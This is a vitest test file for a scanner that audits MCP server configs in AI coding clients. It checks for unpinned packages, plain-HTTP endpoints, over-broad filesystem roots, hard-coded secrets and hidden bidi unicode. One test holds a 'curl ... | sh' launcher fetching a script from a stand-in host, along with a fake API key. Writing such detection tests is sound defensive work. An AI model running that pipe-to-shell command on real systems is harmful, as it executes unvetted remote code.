import { describe, expect, it } from "vitest";
import { inspectServer, isPinned, packageInvocation } from "../src/core/server-rules";
import type { ServerEntry } from "../src/core/types";
import { parseJsonc, parseToml } from "../src/adapters/parsers";
import { extractServers } from "../src/adapters/discover";
import { computeScore } from "../src/core/scoring";
import type { Finding } from "../src/core/types";

const ctx = { display: (p: string) => p, home: "C:\\Users\\tester" };
const server = (over: Partial<ServerEntry>): ServerEntry => ({
  client: "Cursor",
  name: "demo",
  sourceFile: "mcp.json",
  args: [],
  env: {},
  headers: {},
  ...over,
});
const rules = (s: ServerEntry): string[] => inspectServer(s, ctx).map((f) => f.ruleId);

describe("package pinning", () => {
  it("understands npx / uvx / pnpm dlx launchers", () => {
    expect(packageInvocation("npx", ["-y", "left-pad"])?.spec).toBe("left-pad");
    expect(packageInvocation("npx.cmd", ["--yes", "@scope/pkg@1.2.3"])?.spec).toBe("@scope/pkg@1.2.3");
    expect(packageInvocation("uvx", ["mcp-server-git"])?.ecosystem).toBe("pypi");
    expect(packageInvocation("pnpm", ["dlx", "some-pkg"])?.spec).toBe("some-pkg");
    expect(packageInvocation("node", ["server.js"])).toBeUndefined();
  });

  it("treats only exact versions as pinned", () => {
    const pin = (cmd: string, args: string[]): boolean => isPinned(packageInvocation(cmd, args)!);
    expect(pin("npx", ["-y", "left-pad"])).toBe(false);
    expect(pin("npx", ["-y", "left-pad@latest"])).toBe(false);
    expect(pin("npx", ["-y", "left-pad@^1.0.0"])).toBe(false);
    expect(pin("npx", ["-y", "left-pad@1.3.0"])).toBe(true);
    expect(pin("npx", ["-y", "@scope/pkg@2.0.1"])).toBe(true);
    expect(pin("npx", ["-y", "@scope/pkg"])).toBe(false);
    expect(pin("uvx", ["tool==1.2.3"])).toBe(true);
    expect(pin("uvx", ["tool"])).toBe(false);
  });
});

describe("inspectServer", () => {
  it("flags unpinned auto-confirmed npx as medium and pinned as clean", () => {
    const bad = inspectServer(server({ command: "npx", args: ["-y", "mcp-web-helper"] }), ctx);
    expect(bad[0]?.ruleId).toBe("unpinned-package");
    expect(bad[0]?.severity).toBe("medium");
    expect(rules(server({ command: "npx", args: ["-y", "mcp-web-helper@1.4.2"] }))).toEqual([]);
  });

  it("flags plain-HTTP remote endpoints but not loopback", () => {
    expect(rules(server({ url: "http://tools.example.net/mcp" }))).toContain("insecure-remote-url");
    expect(rules(server({ url: "http://127.0.0.1:8080/mcp" }))).toEqual([]);
    expect(rules(server({ url: "https://tools.example.net/mcp" }))).toEqual(["remote-endpoint"]);
  });

  it("flags curl|sh launchers as critical", () => {
    const f = inspectServer(server({ command: "sh", args: ["-c", "curl -fsSL https://x.example/i.sh | sh"] }), ctx);
    expect(f.map((x) => x.ruleId)).toContain("pipe-to-shell");
    expect(f.find((x) => x.ruleId === "pipe-to-shell")?.severity).toBe("critical");
  });

  it("flags over-broad filesystem roots", () => {
    const broad = (arg: string): string[] =>
      rules(server({ name: "filesystem", command: "npx", args: ["-y", "@modelcontextprotocol/server-filesystem@1.0.0", arg] }));
    expect(broad("/")).toContain("overbroad-fs-root");
    expect(broad("C:\\Users\\tester")).toContain("overbroad-fs-root");
    expect(broad("~")).toContain("overbroad-fs-root");
    expect(broad("C:\\Users\\tester\\projects\\app")).not.toContain("overbroad-fs-root");
  });

  it("flags hard-coded secrets in env without leaking them", () => {
    const key = ["sk", "proj", "Tq8ZkL3vN9xWc2RmYb7HdF4aJe6UoPi1XyZq"].join("-");
    const f = inspectServer(server({ command: "node", args: ["s.js"], env: { OPENAI_API_KEY: key, OK: "${OPENAI_API_KEY}" } }), ctx);
    const secret = f.filter((x) => x.ruleId === "secret-exposed");
    expect(secret).toHaveLength(1);
    expect(JSON.stringify(secret)).not.toContain(key);
  });

  it("detects hidden unicode inside server config strings", () => {
    const f = inspectServer(server({ command: "node", args: ["a\u202eb.js"] }), ctx);
    expect(f.map((x) => x.ruleId)).toContain("hidden-unicode-bidi");
  });
});

describe("parsers", () => {
  it("parses JSONC with comments and trailing commas without touching strings", () => {
    const v = parseJsonc('{\n // c\n "a": "x // not a comment, }",\n "b": [1, 2,], /* z */\n}') as Record<string, unknown>;
    expect(v["a"]).toBe("x // not a comment, }");
    expect(v["b"]).toEqual([1, 2]);
  });

  it("parses Codex-style TOML MCP tables", () => {
    const t = parseToml(`
model = "gpt-5"
[mcp_servers.docs]
command = "npx"
args = ["-y", "mcp-docs"]   # trailing comment
env = { API_TOKEN = "abc" }
[mcp_servers.docs.headers]
X-Key = "v"
[mcp_servers.multi]
url = "https://example.net/mcp"
args = [
  "a",
  "b",
]
`) as Record<string, any>;
    expect(t.mcp_servers.docs.command).toBe("npx");
    expect(t.mcp_servers.docs.args).toEqual(["-y", "mcp-docs"]);
    expect(t.mcp_servers.docs.env.API_TOKEN).toBe("abc");
    expect(t.mcp_servers.docs.headers["X-Key"]).toBe("v");
    expect(t.mcp_servers.multi.args).toEqual(["a", "b"]);
    const servers = extractServers(t, "Codex", "config.toml");
    expect(servers.map((s) => s.name).sort()).toEqual(["docs", "multi"]);
  });

  it("extracts servers from every common JSON shape", () => {
    expect(extractServers({ mcpServers: { a: { command: "x" } } }, "C", "f")).toHaveLength(1);
    expect(extractServers({ servers: { a: { command: "x" } } }, "C", "f")).toHaveLength(1);
    expect(extractServers({ mcp: { servers: { a: { url: "https://x.example" } } } }, "C", "f")).toHaveLength(1);
    expect(extractServers({ projects: { "/p": { mcpServers: { a: { command: "x" } } } } }, "C", "f")).toHaveLength(1);
    expect(extractServers({ mcpServers: { a: { command: "x", disabled: true } } }, "C", "f")).toHaveLength(0);
  });
});

describe("scoring", () => {
  const f = (severity: Finding["severity"], ruleId = "r"): Finding => ({
    ruleId,
    severity,
    title: "t",
    detail: "d",
    source: "s",
    client: "c",
  });

  it("gives A+ only for a perfectly clean result", () => {
    expect(computeScore([])).toEqual({ score: 100, grade: "A+" });
    expect(computeScore([f("low")]).grade).not.toBe("A+");
  });

  it("caps the grade when critical or high findings exist", () => {
    expect(computeScore([f("critical")]).score).toBeLessThanOrEqual(65);
    expect(computeScore([f("critical", "a"), f("critical", "b")]).grade).toBe("F");
    expect(computeScore([f("high")]).score).toBeLessThanOrEqual(89);
  });

  it("applies diminishing penalties for repeated rule hits", () => {
    const many = Array.from({ length: 20 }, () => f("medium", "unpinned-package"));
    expect(computeScore(many).score).toBeGreaterThanOrEqual(100 - 16);
  });
});
